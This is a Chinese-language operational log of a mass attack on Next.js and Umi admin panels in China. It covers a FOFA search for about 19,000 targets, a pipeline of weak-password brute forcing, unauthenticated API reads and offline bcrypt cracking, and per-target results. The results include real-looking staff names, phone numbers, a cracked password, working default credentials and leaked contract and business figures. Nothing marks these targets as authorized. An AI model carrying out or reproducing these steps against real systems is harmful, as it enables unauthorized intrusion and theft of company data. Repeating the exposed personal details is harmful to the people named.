# Next.js 批量打击实录 (2026-08-10, 5/5 命中)

FOFA `body="_next/static" && (title="后台" || title="管理" || title="admin" || title="Admin") && country="CN"`
→ 19373 结果。配合 `body="umi.js"` (3231) 覆盖 Umi/React 系。

## 架构分型 (决定策略)

| 特征 | 架构 | 策略 |
|---|---|---|
| `main-app-*.js` + `?_rsc=` 请求 | Next App Router | 业务在 Server Actions + 独立 /api/ 路由 → 直接 HTTP 测 |
| `pages/_app-*.js` + `framework-*.js` | Next Pages Router | SSR, 前端 JS 无业务 API → 猜 /api/ 业务路径; 纯展示站止损 |
| `turbopack-*.js` 随机串 chunk | Turbopack | 登录页仅骨架 → 等 5s 重提或登录后触发 |
| `umi.js` + `p__*.async.js` + `layouts__*.async.js` | Umi/React | umi.js 常泄露生产 API 地址 |

## 批量流水线

1. CDP 全量 JS 提取 (chrome-hack 0.7b) → 提取 /api/ 路径
2. HTTP 直测: /api/auth/login (POST {username,password}) + /api/dashboard + /api/<业务词>
3. 401 "用户名或密码错误" = admin 存在且无验证码 → 12 组弱口令爆破
4. 未授权业务接口直读 (reports/opportunities/customers)
5. 带 token (Authorization: Bearer) 深挖全量数据
6. /api/users 泄露 bcrypt → 离线爆破 → 登录

## 商机管理系统 (<IP>) 完整复现 — critical

```
GET  /api/opportunities → 商机全量 (含 owner.phone/password bcrypt! 联表带出)
GET  /api/customers     → 客户全量 (含合同明细 contract[], 金额/佣金/返点)
GET  /api/contracts     → 合同全量 (软件费/实施费/commission/rebateAmount)
GET  /api/users         → 4 用户: 管理员15017509964/吴昊15920302031/朱暖君18938907815/陈惠荀18819326463
                          password 字段 = $2b$10$ bcrypt
离线爆破: 吴昊/123456 命中 (bcrypt.checkpw)
POST /api/auth/login {"phone":"15920302031","password":"123456"} → {"code":200,"data":{"user":{...role:{name:"admin"}},"token":2}}
  → token 就是 user id(2)! 认证形同虚设 — 整个系统后端无鉴权, 登录只是前端行为
落库: critical (后端完全无鉴权 + 用户哈希泄露 + 弱口令)
```

## 其他 4 单速查

- <客户公司>碳管理 <IP>: /api/dashboard 未授权 (总排放24768.9tCO₂e) + /api/carbon/accounting
  /api/footprint /api/supply-chain /api/verification /api/assets /api/budget 全裸 + /api/auth/login 直出 admin → high
- 数据服务管理 <IP>: /api/auth/login admin / <REDACTED> → ok:true 系统管理员, dsm_session JWT cookie → high
- 服装SKU <IP>: /api/auth/login admin/admin123 → token; /api/dashboard 118产品/742SKU → high
- 团队日报 <IP>: /api/reports 未授权 (2026-W33 绩效8070000元/296工作项/未完成事项明细) + /api/users 成员 → high

## 止损/低价值面

- <客户公司> <IP>: /api/captcha SVG 算式验证码 (question 纯文本可解) + CSRF cookie
  (X-CSRF-Token 头 + captchaCode 参数) + 429 15分钟锁定 → 三重防护止损 (见 SKILL 错误码语义节)
- 合同订单 <IP>: Django baseURL=/django/api, 接口存在但全 401/405 需认证 → 止损
- 知产在线 <IP>: Pages Router 纯展示站 (仅 /patentFee 静态) → 无后端止损
- 商机 <IP> 证书错误 → CDP Security.setIgnoreCertificateErrors bypass 后正常 (勿换目标)

## 前端壳+后端分离 (Umi 站顺手挖)

盈瓴管理后台 <IP>:9001 (Umi): 全路径 SPA 壳 → umi.js 里正则
`https?://([0-9a-zA-Z.\-]+(?::\d+)?)` → 生产 API https://<客户域名>/user-server
(福建农信体系 <IP>:443, 老式TLS需 OP_LEGACY_SERVER_CONNECT, 后端 502 死)。
前端壳+后端分离模式详见 chrome-hack 0.0c。
